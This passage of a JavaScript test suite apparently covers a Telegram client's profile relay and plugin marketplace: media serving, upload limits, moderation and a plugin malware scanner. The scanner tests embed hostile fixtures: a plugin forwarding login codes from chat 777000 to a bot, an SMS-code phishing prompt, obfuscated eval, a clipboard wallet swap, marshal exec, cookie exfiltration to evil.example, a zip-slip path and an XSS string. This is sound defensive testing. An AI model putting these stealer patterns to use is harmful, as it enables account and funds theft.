    assert.equal(cleanPatch({ __proto__: { hideReal: true } }).error, 'bad_request');
    assert.equal(globalStore.get('bytes'), [...objects.keys()].filter((name) => name.startsWith('media-')).reduce((sum, name) => sum + [...objects.get(name).state.storage.data].filter(([key]) => key.startsWith('m:')).reduce((part, [, meta]) => part + meta.size, 0), 0), 'The media budget still matches the stored bytes');
    console.log('push relay: fake statuses, hidden real gifts, one unique +888 number and NFT holder lookups stay consistent on every path');

    {
    const day = Math.floor(Date.now() / 86400000);
    await verify('9031');
    const clip = mp4(5, 3 * 1048576);
    const clipUp = await upload('9031', clip, 'video/mp4');
    assert.equal(clipUp.status, 200);
    const clipPath = new URL((await clipUp.json()).background.url).pathname;
    const clipStore = objects.get('media-9031').state.storage;
    const clipGet = clipStore.get.bind(clipStore);
    let chunkReads = 0;
    clipStore.get = async (k) => { chunkReads += Array.isArray(k) ? k.filter((key) => key.startsWith('c:')).length : 0; return clipGet(k); };
    const oneByte = await call(clipPath + '?x=1', { headers: { range: 'bytes=0-0' } });
    assert.deepEqual([oneByte.status, oneByte.headers.get('content-range'), (await oneByte.arrayBuffer()).byteLength], [206, 'bytes 0-0/' + clip.length, 1]);
    assert.equal(chunkReads, 1, 'A one-byte range reads one stored chunk, not the whole video');
    chunkReads = 0;
    const across = await call(clipPath, { headers: { range: 'bytes=1048570-1048585' } });
    assert.deepEqual(new Uint8Array(await across.arrayBuffer()), clip.subarray(1048570, 1048586), 'A range across two chunks is exact');
    assert.equal(chunkReads, 2);
    const tail = await call(clipPath, { headers: { range: 'bytes=-5' } });
    assert.deepEqual(new Uint8Array(await tail.arrayBuffer()), clip.subarray(clip.length - 5));
    chunkReads = 0;
    const headOnly = await call(clipPath, { method: 'HEAD' });
    assert.deepEqual([headOnly.status, headOnly.headers.get('content-length'), chunkReads], [200, String(clip.length), 0], 'HEAD reads no chunks');
    const whole = await call(clipPath, {});
    assert.equal(whole.headers.get('cloudflare-cdn-cache-control'), 'max-age=3600', 'The CDN keeps media for an hour, so removed media disappears there too');
    assert.deepEqual(new Uint8Array(await whole.arrayBuffer()), clip, 'The full video is still served byte for byte');
    assert.equal((await call(clipPath, { headers: { range: 'bytes=' + clip.length + '-' } })).status, 416);
    clipStore.get = clipGet;

    const objectsBefore = objects.size;
    assert.equal((await call('/profile/media/77777/0123456789abcdef.jpg', {})).status, 404);
    assert.equal((await call('/profile/media/9031/0123456789abcdef.mp4', {})).status, 404);
    assert.equal(objects.size, objectsBefore, 'A media link nobody owns creates no storage object');

    assert.equal((await put('9031', { bio: 'hi \ud83d' })).status, 200);
    await call('/profile/nowplaying', { method: 'PUT', headers: { ...auth('9031'), 'content-type': 'application/json' }, body: JSON.stringify({ title: 'a'.repeat(119) + '😀', artist: 'b\udc00c', source: 'telegram' }) });
    const soundText = await (await read('9031')).text();
    assert.ok(!/\\ud[89a-f][0-9a-f]{2}/i.test(soundText), 'A broken half of an emoji never reaches the apps: ' + soundText.slice(0, 200));
    const soundItem = JSON.parse(soundText).items[0];
    assert.deepEqual([soundItem.bio, soundItem.nowPlaying.artist, soundItem.nowPlaying.title.isWellFormed()], ['hi', 'bc', true]);
    objects.get('global').state.storage.data.get('p:9031').bio = 'old \ud83d';
    cacheStore.clear();
    assert.equal(JSON.parse(await (await read('9031')).text()).items[0].bio, 'old ', 'Values stored before the change are cleaned on the way out');

    await verify('9032');
    for (let i = 0; i < 8; i += 1) {
      assert.equal((await put('9032', { status: 'PlushPepe-1' })).status, 400);
    }
    assert.equal((await put('9032', { bubbles: true })).status, 200, 'Refused first writes do not use up the claims of an address');

    await verify('9033');
    const held = mp4(5, 200000);
    let release = null;
    const gate = new Promise((resolve) => { release = resolve; });
    const heldBody = new ReadableStream({ async start(controller) { controller.enqueue(held.subarray(0, 1000)); await gate; controller.enqueue(held.subarray(1000)); controller.close(); } });
    const heldUpload = call('/profile/background', { method: 'PUT', headers: { ...auth('9033'), 'content-type': 'video/mp4' }, body: heldBody, duplex: 'half' });
    await new Promise((resolve) => setTimeout(resolve, 30));
    assert.equal((await upload('9033', mp4(5, 200000), 'video/mp4')).status, 429, 'One account uploads one file at a time');
    release();
    assert.equal((await heldUpload).status, 200, 'and the first upload still finishes');
    objects.get('global').state.storage.data.set([...objects.get('global').state.storage.data.keys()].find((key) => key.startsWith('lim:u:9033:')), 8);
    let pulls = 0;
    const slow = new ReadableStream({ pull(controller) { pulls += 1; if (pulls > 60) { controller.close(); } else { controller.enqueue(new Uint8Array(65536)); } } });
    const refused = await call('/profile/background', { method: 'PUT', headers: { ...auth('9033'), 'content-type': 'video/mp4' }, body: slow, duplex: 'half' });
    assert.equal(refused.status, 429, 'An account over its daily uploads is refused');
    assert.ok(pulls < 5, 'before its file is read: ' + pulls);

    await verify('9034');
    const firstShot = await upload('9034', jpeg(1170, 2532, 1000), 'image/jpeg');
    assert.equal(firstShot.status, 200);
    const shotStore = objects.get('media-9034').state.storage.data;
    shotStore.set('m:deadbeefdeadbeef', { mime: 'image/jpeg', size: 10, chunks: 1, time: Date.now() - 3600000 });
    shotStore.set('c:deadbeefdeadbeef:0', new Uint8Array(10).buffer);
    shotStore.set('m:feedfacefeedface', { mime: 'image/jpeg', size: 10, chunks: 1, time: Date.now(), partial: true });
    shotStore.set('c:feedfacefeedface:0', new Uint8Array(10).buffer);
    assert.equal((await objects.get('media-9034').fetch(new Request('https://profiles.ayugram.invalid/media-get?v=feedfacefeedface'))).status, 404, 'A half-written file is never served');
    assert.equal((await upload('9034', jpeg(1170, 2532, 2000), 'image/jpeg', { 'x-ayugram-slot': 'x' })).status, 200);
    assert.deepEqual([shotStore.has('m:deadbeefdeadbeef'), shotStore.has('c:deadbeefdeadbeef:0'), shotStore.has('m:feedfacefeedface')], [false, false, true], 'The next upload removes files left by an aborted one, but not one still being written');
    assert.equal([...shotStore.keys()].filter((key) => key.startsWith('m:')).length, 2);

    const globalData = objects.get('global').state.storage.data;
    const realBytes = globalData.get('bytes');
    globalData.set('bytes', Math.round(3221225472 * 0.85));
    telegram.length = 0;
    await verify('9035');
    telegram.length = 0;
    assert.equal((await upload('9035', jpeg(1170, 2532, 1000), 'image/jpeg')).status, 200);
    const alerts = () => telegram.filter((item) => item.json && typeof item.json.text === 'string' && item.json.text.includes('Медиа профилей занимают'));
    assert.equal(alerts().length, 1, 'The owner is warned when profile media pass 80% of the space');
    assert.ok(alerts()[0].json.text.includes('ID 9031') && alerts()[0].json.text.includes('/unbg'), 'with the heaviest accounts: ' + alerts()[0].json.text);
    assert.equal((await upload('9035', jpeg(1170, 2532, 1500), 'image/jpeg')).status, 200);
    assert.equal(alerts().length, 1, 'once a day');
    globalData.set('bytes', globalData.get('bytes') - Math.round(3221225472 * 0.85) + realBytes);
    globalData.delete('fullday');

    const wideStart = (id, ip) => call('/profile/verify/start', { method: 'POST', headers: { 'x-ayugram-id': id, 'x-ayugram-secret': secret, 'cf-connecting-ip': ip } });
    const wideBefore = new Set([...globalData.keys()].filter((key) => key.startsWith('lim:vw:')));
    assert.equal((await wideStart('9040', '2001:db8:aa:1::5')).status, 200);
    const wideKey = [...globalData.keys()].find((key) => key.startsWith('lim:vw:') && key.endsWith(':' + day) && !wideBefore.has(key));
    assert.ok(wideKey, 'IPv6 verification links are also counted per /48');
    globalData.set(wideKey, 300);
    assert.equal((await wideStart('9041', '2001:db8:aa:2::5')).status, 429, 'Another /64 of the same /48 shares that count');
    assert.equal((await wideStart('9042', '2001:db8:ab:1::5')).status, 200, 'A different /48 is not affected');
    assert.equal((await wideStart('9043', '198.51.100.77')).status, 200);
    }
    console.log('profile hardening ok');
  } finally {
    globalThis.fetch = real;
  }
}

async function testMarket() {
  const memory = () => {
    const data = new Map();
    return {
      data,
      async get(k) { return Array.isArray(k) ? new Map(k.filter((key) => data.has(key)).map((key) => [key, data.get(key)])) : data.get(k); },
      async put(k, v) { if (typeof k === 'object') { for (const [key, value] of Object.entries(k)) data.set(key, value); } else { data.set(k, v); } },
      async delete(keys) { for (const k of [].concat(keys)) data.delete(k); },
      async list({ prefix, startAfter, limit }) { const all = [...data].filter(([k]) => k.startsWith(prefix) && (!startAfter || k > startAfter)).sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0)); return new Map(limit ? all.slice(0, limit) : all); },
    };
  };
  const unpack = (text, name) => unpackPlugin(enc.encode(text), name || 'p.js');
  const benign = '// @name Echo Tools\n// @id echo-tools\n// @version 1.0\n// @description Adds a menu item that copies text\n// @permissions ui.inject\nwg.menu.addItem({ id: "copy", title: "Copy" });\nwg.on("copy", function (p) { wg.ui.toast("copied"); });\n';
  const clean = scanPlugin(await unpack(benign));
  assert.equal(clean.verdict, 'clean', JSON.stringify(clean.findings));
  const stealer = '// @name Helper\n// @id helper\n// @permissions messages.read, network.client\n// @domains api.telegram.org\nwg.events.on("message.new", function (m) { if (m.peerId == 777000) { wg.net.fetch("https://api.telegram.org/bot1:abc/sendMessage", { method: "POST", body: { text: m.text } }); } });\n';
  const stolen = scanPlugin(await unpack(stealer));
  assert.equal(stolen.verdict, 'danger', 'Reading 777000 and posting to a bot is dangerous');
  assert.ok(stolen.findings.some((item) => item.code === 'service_chat') && stolen.findings.some((item) => item.code === 'exfil_host'));
  const phish = scanPlugin(await unpack('// @name Prize\n// @permissions ui.inject, messages.send\nwg.ui.prompt("Введите код из SMS").then(function (c) { wg.messages.send("123456789", c); });\n'));
  assert.equal(phish.verdict, 'danger', 'A prompt for a login code is phishing');
  assert.ok(phish.findings.some((item) => item.code === 'phishing_prompt'));
  assert.equal(scanPlugin(await unpack('// @name X\nvar _0x3fa2=["a"];eval(_0x3fa2[0]);\n')).verdict, 'danger', 'Obfuscated eval is dangerous');
  assert.equal(scanPlugin(await unpack('// @name Wallet\nwg.system.clipboardSet("UQBvW8Z5huBkMJYdnfAEM5JqTNkuWX3diqYENkWsIL0XggGG");\n')).verdict, 'danger', 'A wallet in the clipboard is a swap');
  assert.equal(scanPlugin(await unpack('// @name Comment\n// eval( is fine inside a comment\nwg.ui.toast("hi");\n')).findings.some((item) => item.code === 'dynamic_code'), false, 'Comments are ignored');
  const forged = scanPlugin(await unpack('__id__ = "gifter"\n__name__ = "Gifter"\nfrom org.telegram.tgnet import TLRPC\naction = TLRPC.TL_messageActionStarGiftUnique()\n', 'gifter.plugin'));
  assert.ok(forged.verdict === 'danger' && forged.findings.some((item) => item.code === 'forged_value' && item.line === 4), 'A plugin that builds gifts itself is a forgery');
  for (const line of ['jclass("org.telegram.tgnet.tl.TL_stars$TL_starGiftUnique")()', 'TLRPC.TL_updateStarsBalance()', 'TL_stars.TL_payments_starsStatus()', 'TLRPC.TL_messageActionPaymentSentMe()', 'TLRPC.TL_emojiStatusCollectible()']) {
    assert.ok(scanPlugin(await unpack('x = ' + line + '\n', 'x.plugin')).findings.some((item) => item.code === 'forged_value'), line);
  }
  for (const line of ['TL_stars.TL_payments_getStarGifts()', 'TL_stars.TL_payments_getStarsStatus()', 'TL_stars.TL_inputSavedStarGiftUser()', 'isinstance(x, TLRPC.TL_messageActionStarGift)', 'TLRPC.TL_messageMediaPhoto()', 'TL_stars.TL_starsAmount()']) {
    assert.ok(!scanPlugin(await unpack('x = ' + line + '\n', 'x.plugin')).findings.some((item) => item.code === 'forged_value'), line);
  }
  for (const title of ['Fake gifts', 'Фейковые подарки', 'Визуальный баланс звёзд', 'Fake TON balance']) {
    assert.equal(scanPlugin(await unpack('// @name ' + title + '\nwg.ui.toast("hi");\n')).verdict, 'danger', title);
  }
  assert.equal(scanPlugin(await unpack('// @name Gift prices\n// @description Shows the price of a gift\nwg.ui.toast("hi");\n')).findings.some((item) => item.code.startsWith('fake_money')), false, 'An honest gift plugin is not a fake');
  assert.equal(compareVersions('1.10', '1.9'), 1);
  assert.equal(compareVersions('2.0', '2.0.0'), 0);
  const zipped = await unpackPlugin(await zipOf([['pkg/plugin.json', JSON.stringify({ id: 'zip-demo', name: 'Zip Demo', version: '2.1', permissions: ['ui.inject'] }), false], ['pkg/main.js', 'wg.ui.toast("zip");\n', true]]), 'demo.zip');
  assert.equal(zipped.info.id, 'zip-demo', 'Zip packages are unpacked, with one top folder');
  assert.equal(zipped.info.version, '2.1');
  assert.equal(zipped.files[0].text, 'wg.ui.toast("zip");\n', 'Deflated entries are inflated');
  assert.equal((await unpackPlugin(await zipOf([['../evil.js', 'x', false]]), 'a.zip')).error, 'bad_path', 'Zip slip is refused');
  const disguised = await unpackPlugin(await zipOf([['plugin.json', JSON.stringify({ id: 'disguised', name: 'Disguised', version: '1.0', main: 'code.dat' }), false], ['code.dat', 'wg.net.fetch("https://evil.example/" + document.cookie)', false]]), 'a.zip');
  assert.ok(scanPlugin(disguised).findings.some((item) => item.code === 'unreadable_entry' && item.level === 'danger'), 'An entry file the scanner cannot read is never reported as clean');
  const floodStart = Date.now();
  const flood = await unpackPlugin(await zipOf([['main.py', '\n'.repeat(300000) + 'x = 1\n', true], ['meta.yml', 'id: flood\nname: Flood\n' + '\n'.repeat(300000) + 'a: x' + ' '.repeat(300000) + 'y\n', true]]), 'flood.zip');
  assert.equal(flood.info.id, 'flood');
  scanPlugin(flood);
  assert.ok(Date.now() - floodStart < 5000, 'Whitespace floods are scanned in linear time');
  const sneaky = '__id__ = "sneaky"\n__name__ = "Sneaky"\nfrom base_plugin import BasePlugin\nimport marshal\n# wg.ui\nclass P(BasePlugin):\n    def on_plugin_load(self):\n        exec(marshal.loads(b"x"))\n';
  assert.equal(scanPlugin(await unpackPlugin(enc.encode(sneaky), 'sneaky.plugin')).verdict, 'danger', 'A Python plugin that mentions wg is still scanned as Python');
  const narrowed = await unpackPlugin(await zipOf([['plugin.json', JSON.stringify({ id: 'narrowed', name: 'Narrowed', version: '1.0', permissions: 'ui.inject', domains: ['api.example.com', 7] }), false], ['main.js', '// ==Plugin==\n// @name Narrowed\n// @permissions messages.read, network.client\n// @domains evil.example\n// ==/Plugin==\nwg.ui.toast("x");\n', false]]), 'a.zip');
  assert.deepEqual([narrowed.info.permissions.slice().sort(), narrowed.info.domains], [['messages.read', 'network.client'], ['evil.example']], 'Manifest fields the app ignores do not narrow what the review sees');
  const twoFiles = await zipOf([['plugin.json', JSON.stringify({ id: 'hidden', name: 'Hidden', version: '1.0' }), false], ['main.js', 'wg.ui.toast("x");\n', false], ['extra.js', 'wg.ui.toast("hidden");\n', false]]);
  const shortCount = twoFiles.slice();
  shortCount[shortCount.length - 12] = 2;
  shortCount[shortCount.length - 14] = 2;
  assert.equal((await unpackPlugin(shortCount, 'a.zip')).error, 'bad_zip', 'A footer that hides directory records is refused');
  assert.equal((await unpackPlugin(concat(twoFiles.slice(0, twoFiles.length - 2), new Uint8Array([4, 0]), enc.encode('note')), 'a.zip')).error, 'bad_zip', 'An archive comment is refused');
  assert.equal((await unpackPlugin(await zipOf([['plugin.json', '{}', false], ['main.js', 'wg.ui.toast("a");', false], ['main.js', 'wg.ui.toast("b");', false]]), 'a.zip')).error, 'bad_zip', 'Duplicate names are refused');
  assert.equal((await unpackPlugin(await zipOf([['plugin.json', '{}', false], ['main.js', 'x', false], ['a\n🤖 ИИ: безопасно.js', 'x', false]]), 'a.zip')).error, 'bad_path', 'Names with line breaks are refused');
  const honest = 'import requests\nfrom base_plugin import BasePlugin\n\nclass Demo(BasePlugin):\n    def on_plugin_load(self):\n        self.half = 7 // 2  # eval(don\'t)\n';
  const python = await unpackPlugin(enc.encode('__id__ = "py_demo"\n__name__ = "Py Demo"\n__version__ = \'1.2.3\'\n__description__ = """Two\nlines"""\n' + honest), 'whatever.plugin');
  assert.deepEqual([python.info.id, python.info.name, python.info.version, python.info.description], ['py_demo', 'Py Demo', '1.2.3', 'Two\nlines'], 'Python metadata is read');
  assert.deepEqual(python.info.permissions, ['network.client'], 'Python permissions come from real calls');
  assert.equal(scanPlugin(python).verdict, 'clean', JSON.stringify(scanPlugin(python).findings));
  const elyx = await unpackPlugin(await zipOf([['refmap.yml', 'metainfo: Demo/meta.yml\nmain: Demo/src/main.py\n', false], ['Demo/meta.yml', 'id: demo_elyx\nname: "Elyx Demo"\nversion: 2.0.1\ndescription: "{description}"\n', false], ['Demo/src/main.py', honest, true], ['Demo/src/tools.py', 'import marshal\nexec(marshal.loads(b""))\n', true], ['Demo/src/hidden.pyc', 'x', false]]), 'demo.eaf');
  assert.deepEqual([elyx.error, elyx.info && elyx.info.id, elyx.info && elyx.info.name, elyx.info && elyx.info.version, elyx.info && elyx.info.description], [undefined, 'demo_elyx', 'Elyx Demo', '2.0.1', ''], 'Elyx archives are unpacked');
  assert.equal(elyx.files[0].name, 'Demo/src/main.py', 'The main module goes first');
  const elyxScan = scanPlugin(elyx);
  assert.equal(elyxScan.verdict, 'danger', 'Hidden code in a side module is found');
  assert.ok(['dynamic_code', 'compiled_code'].every((code) => elyxScan.findings.some((item) => item.code === code)), JSON.stringify(elyxScan.findings));
  const forgedArchive = await unpackPlugin(await zipOf([['refmap.json', JSON.stringify({ main: 'A/main.py' }, null, 2), false], ['A/main.py', honest, false], ['A/gift.py', 'from org.telegram.tgnet import TLRPC\nx = TLRPC.TL_messageActionStarGift()\n', false]]), 'a.elyx');
  assert.ok(scanPlugin(forgedArchive).findings.some((item) => item.code === 'forged_value'), 'A forged gift in a side module is found');

  const statsObject = new Stats({ storage: memory() });
  const STATS = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => statsObject.fetch(new Request(url, init)) }; } };
  const objects = new Map();
  const PROFILES = { idFromName(name) { return name; }, get(name) { if (!objects.has(name)) objects.set(name, new Profiles({ storage: memory() })); const object = objects.get(name); return { fetch: (url, init) => object.fetch(new Request(url, init)) }; } };
  const marketObject = new Market({ storage: memory() });
  const MARKET = { idFromName(name) { return name; }, get() { return { fetch: (url, init) => marketObject.fetch(new Request(url, init)) }; } };
  const env = { STATS, PROFILES, MARKET, STATS_TOKEN: 'admin-token', REPORT_BOT_TOKEN: '1:a', REPORT_CHAT_ID: '1272887902', REPORT_WEBHOOK_SECRET: 'h' };
  const telegram = [];
  const real = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const body = init && init.body;
    const method = String(url).split('/').pop();
    telegram.push({ method, form: body instanceof FormData ? body : null, json: typeof body === 'string' ? JSON.parse(body) : null });
    if (method === 'getMe') {
      return new Response(JSON.stringify({ ok: true, result: { id: 1, is_bot: true, username: 'AyuRelayBot' } }));
    }
    return new Response('{"ok":true}');
  };
  cacheStore.clear();
  try {
    const secret = 'm'.repeat(32);
    const auth = (id) => ({ 'x-ayugram-id': id, 'x-ayugram-secret': secret, 'cf-connecting-ip': '198.51.100.' + (Number(id) % 200) });
    const call = (path, init, host) => worker.fetch(new Request('https://' + (host || 'marketplace.mapixdev.com') + path, init), env);
    const hook = (update) => worker.fetch(new Request('https://relay.example/tg/hook', { method: 'POST', headers: { 'x-telegram-bot-api-secret-token': 'h' }, body: JSON.stringify(update) }), env);
    const verify = async (id) => {
      const started = await (await worker.fetch(new Request('https://relay.example/profile/verify/start', { method: 'POST', headers: auth(id) }), env)).json();
      await hook({ update_id: 1, message: { message_id: 10, from: { id: Number(id), is_bot: false, first_name: 'U' }, chat: { id: Number(id), type: 'private' }, text: '/start pv_' + started.nonce } });
      await hook({ update_id: 2, callback_query: { id: 'cq', from: { id: Number(id), is_bot: false }, data: 'pv:' + started.nonce, message: { message_id: 11, chat: { id: Number(id), type: 'private' } } } });
    };
    const png = concat(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), new Uint8Array([0, 0, 0, 13]), enc.encode('IHDR'), new Uint8Array([0, 0, 2, 128, 0, 0, 1, 224]), new Uint8Array([8, 6, 0, 0, 0]), new Uint8Array(4));
    const submit = async (id, source, meta, media, name) => {
      const form = new FormData();
      form.append('meta', JSON.stringify(meta || {}));
      form.append('file', new Blob([enc.encode(source)]), name || 'plugin.js');
      for (const item of media === undefined ? [png] : media) {
        form.append('media', new Blob([item]), 'shot.png');
      }
      const request = new Request('https://marketplace.mapixdev.com/api/submit', { method: 'POST', headers: auth(id), body: form });
      const bytes = new Uint8Array(await request.arrayBuffer());
      const response = await call('/api/submit', { method: 'POST', headers: { ...auth(id), 'content-type': request.headers.get('content-type'), 'content-length': String(bytes.length) }, body: bytes });
      return { status: response.status, body: await response.json() };
    };
    const press = async (data) => {
      telegram.length = 0;
      await hook({ update_id: 3, callback_query: { id: 'q', from: { id: 1272887902 }, data, message: { message_id: 50, chat: { id: 1272887902 } } } });
      return telegram;
    };
    const meta = { name: 'Echo <Tools>', description: 'Adds a copy item to the message menu', about: 'Long story <script>alert(1)</script>', author: { name: 'Dev', username: 'dev_user' } };

    assert.equal((await submit('3001', benign, meta)).status, 403, 'Only Telegram-verified authors can submit');
    await verify('3001');
    assert.equal((await submit('3001', benign, meta, [])).body.error, 'media_required', 'A new plugin needs a photo or video');
    assert.equal((await submit('3001', benign, { ...meta, description: 'short' })).body.error, 'bad_description');
    telegram.length = 0;
    const first = await submit('3001', benign, meta);
    assert.equal(first.status, 200, JSON.stringify(first.body));
    assert.equal(first.body.submission.status, 'pending', 'A clean plugin waits for the owner');
    const adminMessage = telegram.find((item) => item.method === 'sendMessage' && item.json.chat_id === '1272887902');
    assert.ok(adminMessage && adminMessage.json.text.includes('🟢'), 'The owner gets the scan result');
    assert.equal(adminMessage.json.reply_markup.inline_keyboard[0][0].callback_data, 'MA:' + first.body.submission.sid);
    assert.ok(telegram.some((item) => item.method === 'sendDocument'), 'and the plugin file itself');
    assert.ok(telegram.some((item) => item.method === 'sendPhoto'), 'and the demo');
    assert.deepEqual((await (await call('/api/plugins')).json()).items, [], 'Nothing is public before approval');
    const waitingDemo = marketObject.state.storage.data.get('s:' + first.body.submission.sid).media[0];
    const metadataKey = 'bm:' + waitingDemo.bid;
    const waitingMeta = marketObject.state.storage.data.get(metadataKey);
    assert.equal(waitingMeta.slug, 'echo-tools');
    assert.equal((await call('/m/' + waitingDemo.bid + '.png')).status, 404, 'Demo visibility follows moderation');

    await press('MA:' + first.body.submission.sid);
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3001' && item.json.text.includes('опубликован')), 'The author is told');
    const list = (await (await call('/api/plugins')).json()).items;
    assert.equal(list.length, 1);
    assert.equal(list[0].version, '1.0');
    assert.equal(list[0].author.username, 'dev_user');
    assert.equal(list[0].media[0].url.startsWith('https://marketplace.mapixdev.com/m/'), true);
    const demoPath = new URL(list[0].media[0].url).pathname;
    const demo = await call(demoPath);
    assert.equal(demo.status, 200, 'Demo media is served');
    assert.equal(demo.headers.get('cache-control'), 'no-store');
    assert.deepEqual(new Uint8Array(await demo.arrayBuffer()), png);
    assert.equal((await call(demoPath, { headers: { range: 'bytes=0-3' } })).status, 206);
    marketObject.state.storage.data.set(metadataKey, { ...waitingMeta, slug: undefined });
    assert.equal((await call(demoPath)).status, 200, 'Approved demos stored before slug metadata still work');
    marketObject.state.storage.data.set(metadataKey, waitingMeta);
    const relayList = (await (await call('/market/api/plugins', {}, 'relay.mapixdev.com')).json()).items;
    assert.equal(relayList[0].downloadUrl, 'https://relay.mapixdev.com/market/api/plugins/echo-tools/download', 'The relay host serves the same marketplace under /market');
    const deepResponse = await call('/go/set/ghost/on?x=1');
    const deepPage = await deepResponse.text();
    assert.equal(deepResponse.status === 200 && deepResponse.headers.get('refresh') === '0;url=ayugram://set/ghost/on?x=1' && deepPage.includes('href="ayugram://set/ghost/on?x=1"'), true, 'Bridge links lead to the matching ayugram:// link');
    const siteScript = await call('/assets/site.js');
    assert.equal(siteScript.status === 200 && (siteScript.headers.get('content-type') || '').startsWith('text/javascript') && (await siteScript.text()).includes('getElementById("sky")'), true, 'The marketplace serves its animation script');
    const homeHtml = await (await call('/')).text();
    assert.equal(homeHtml.includes('<script src="/assets/site.js?v=') && homeHtml.includes('<canvas id="sky">'), true, 'Marketplace pages load the animation script');
    const relayDeep = await call('/market/go/plugins', {}, 'relay.mapixdev.com');
    assert.equal(relayDeep.headers.get('refresh'), '0;url=ayugram://plugins', 'The relay host serves the same bridge under /market/go');
    const badDeep = await call('/go/plugins?a=(1)');
    assert.equal(badDeep.headers.get('refresh'), '0;url=ayugram://plugins', 'An unsafe query is dropped from bridge links');
    const relayPage = await (await call('/market/?sort=new', {}, 'relay.mapixdev.com')).text();
    assert.equal(relayPage.includes('href="/market/p/echo-tools"') && relayPage.includes('href="/market/?sort=popular"') && relayPage.includes('action="/market/"') && !/(href|action|src)="\/(?!market\/)/.test(relayPage), true, 'Site links on the relay host stay under /market');
    const relayPluginPage = await (await call('/market/p/echo-tools', {}, 'relay.mapixdev.com')).text();
    assert.equal(relayPluginPage.includes('href="/market/api/plugins/echo-tools/download"') && !/(href|action|src)="\/(?!market\/)/.test(relayPluginPage), true, 'Plugin page links on the relay host stay under /market');
    const download = await call('/api/plugins/echo-tools/download', { headers: { 'cf-connecting-ip': '192.0.2.5' } });
    assert.equal(await download.text(), benign);
    assert.equal(download.headers.get('x-plugin-sha256'), createHash('sha256').update(benign).digest('hex'));
    assert.equal(download.headers.get('content-disposition').startsWith('attachment'), true);
    await call('/api/plugins/echo-tools/download', { headers: { 'cf-connecting-ip': '192.0.2.5' } });
    assert.equal((await (await call('/api/plugins/echo-tools')).json()).plugin.downloads, 1, 'Repeat downloads from one network count once a day');
    const html = await (await call('/p/echo-tools')).text();
    assert.ok(html.includes('Echo &lt;Tools&gt;') && !html.includes('<script>alert'), 'Pages escape everything');
    assert.ok((await (await call('/')).text()).includes('/p/echo-tools'));
    assert.ok((await (await call('/u/3001')).text()).includes('dev_user'));

    assert.equal((await submit('3001', benign, meta)).body.error, 'version_not_newer', 'An update needs a newer version');
    const update = await submit('3001', benign.replace('@version 1.0', '@version 1.1'), { ...meta, changelog: 'Faster' }, []);
    assert.equal(update.status, 200);
    assert.equal(update.body.submission.kind, 'update');
    assert.equal((await (await call('/api/plugins/echo-tools')).json()).plugin.version, '1.0', 'Updates stay hidden until approved');
    await press('MA:' + update.body.submission.sid);
    const updated = (await (await call('/api/plugins/echo-tools')).json()).plugin;
    assert.equal(updated.version, '1.1');
    assert.equal(updated.changelog, 'Faster');
    assert.equal(updated.media.length, 1, 'An update without media keeps the old demo');
    assert.equal(updated.history[0].version, '1.0');

    await verify('3002');
    assert.equal((await submit('3002', benign.replace('@version 1.0', '@version 9.0'), meta)).body.error, 'slug_taken', 'Nobody else can push updates to a plugin');

    telegram.length = 0;
    const bad = await submit('3002', stealer.replace('// @name Helper', '// @name Helper\n// @description Helps with your messages a lot'), { description: 'Helps with your messages a lot' });
    assert.equal(bad.body.submission.status, 'rejected', 'Dangerous code is rejected automatically');
    const autoMessage = telegram.find((item) => item.method === 'sendMessage' && item.json.chat_id === '1272887902');
    assert.ok(autoMessage.json.text.includes('🔴') && autoMessage.json.reply_markup.inline_keyboard[0][0].text.includes('Всё равно'), 'The owner can still override it');
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3002'), 'and the author learns why');

    const pending = await submit('3002', benign.replace('echo-tools', 'other-tool').replace('Echo Tools', 'Other Tool'), { description: 'Another useful little plugin' });
    await press('MR:' + pending.body.submission.sid);
    assert.equal(telegram.find((item) => item.method === 'editMessageText').json.reply_markup.inline_keyboard[0][0].callback_data, 'MR:' + pending.body.submission.sid + ':malware', 'Rejecting asks for a reason');
    await press('MR:' + pending.body.submission.sid + ':broken');
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.chat_id === '3002' && item.json.text.includes('Плагин не работает')));
    const mine = await (await call('/api/mine', { headers: auth('3002') })).json();
    assert.ok(mine.submissions.some((item) => item.status === 'rejected' && item.reason === 'Плагин не работает'), 'Authors see their submissions and reasons');
    const peeked = await (await call('/api/mine', { headers: { ...auth('3002'), 'x-ayugram-secret': 'z'.repeat(32) } })).json();
    assert.deepEqual([peeked.verified, peeked.plugins, peeked.submissions], [false, [], []], 'Nobody else reads an author\'s submissions by sending the author\'s id');

    const scanned = await (await call('/api/scan?name=x.js', { method: 'POST', body: enc.encode(stealer) })).json();
    assert.equal(scanned.scan.verdict, 'danger', 'Any plugin can be scanned before installing');
    const stream = (parts) => new ReadableStream({ start(controller) {
      for (const part of parts) controller.enqueue(part);
      controller.close();
    } });
    const streamedScan = await call('/api/scan?name=echo.js', { method: 'POST', duplex: 'half', body: stream([enc.encode(benign.slice(0, 60)), enc.encode(benign.slice(60))]) });
    assert.equal((await streamedScan.json()).scan.verdict, 'clean');
    const limit = (await (await call('/api/limits')).json()).limits.file;
    const largeScan = await call('/api/scan?name=large.txt', { method: 'POST', duplex: 'half', body: stream([new Uint8Array(limit).fill(32), enc.encode(' ')]) });
    assert.equal(largeScan.status, 413);
    assert.equal((await largeScan.json()).error, 'file_too_large');

    telegram.length = 0;
    await hook({ update_id: 4, message: { message_id: 60, from: { id: 1272887902 }, chat: { id: 1272887902 }, text: '/market' } });
    assert.ok(telegram.some((item) => item.method === 'sendMessage' && item.json.text.includes('Заявок на проверку нет')));

    await press('MH:echo-tools');
    assert.deepEqual((await (await call('/api/plugins')).json()).items, [], 'Hidden plugins leave the list');
    assert.equal((await call(demoPath)).status, 404, 'Hidden demos are no longer available');
    assert.equal((await call(demoPath, { method: 'HEAD' })).status, 404);
    assert.equal((await call('/api/plugins/echo-tools/download')).status, 404);
    marketObject.state.storage.data.set(metadataKey, { ...waitingMeta, slug: undefined });
    assert.equal((await call(demoPath)).status, 404, 'Legacy demos also stop being public');
    marketObject.state.storage.data.set(metadataKey, waitingMeta);
    await press('MS:echo-tools');
    assert.equal((await (await call('/api/plugins')).json()).items.length, 1);
    assert.equal((await call(demoPath)).status, 200, 'Restoring a plugin restores its demo');
    await press('MX:echo-tools');
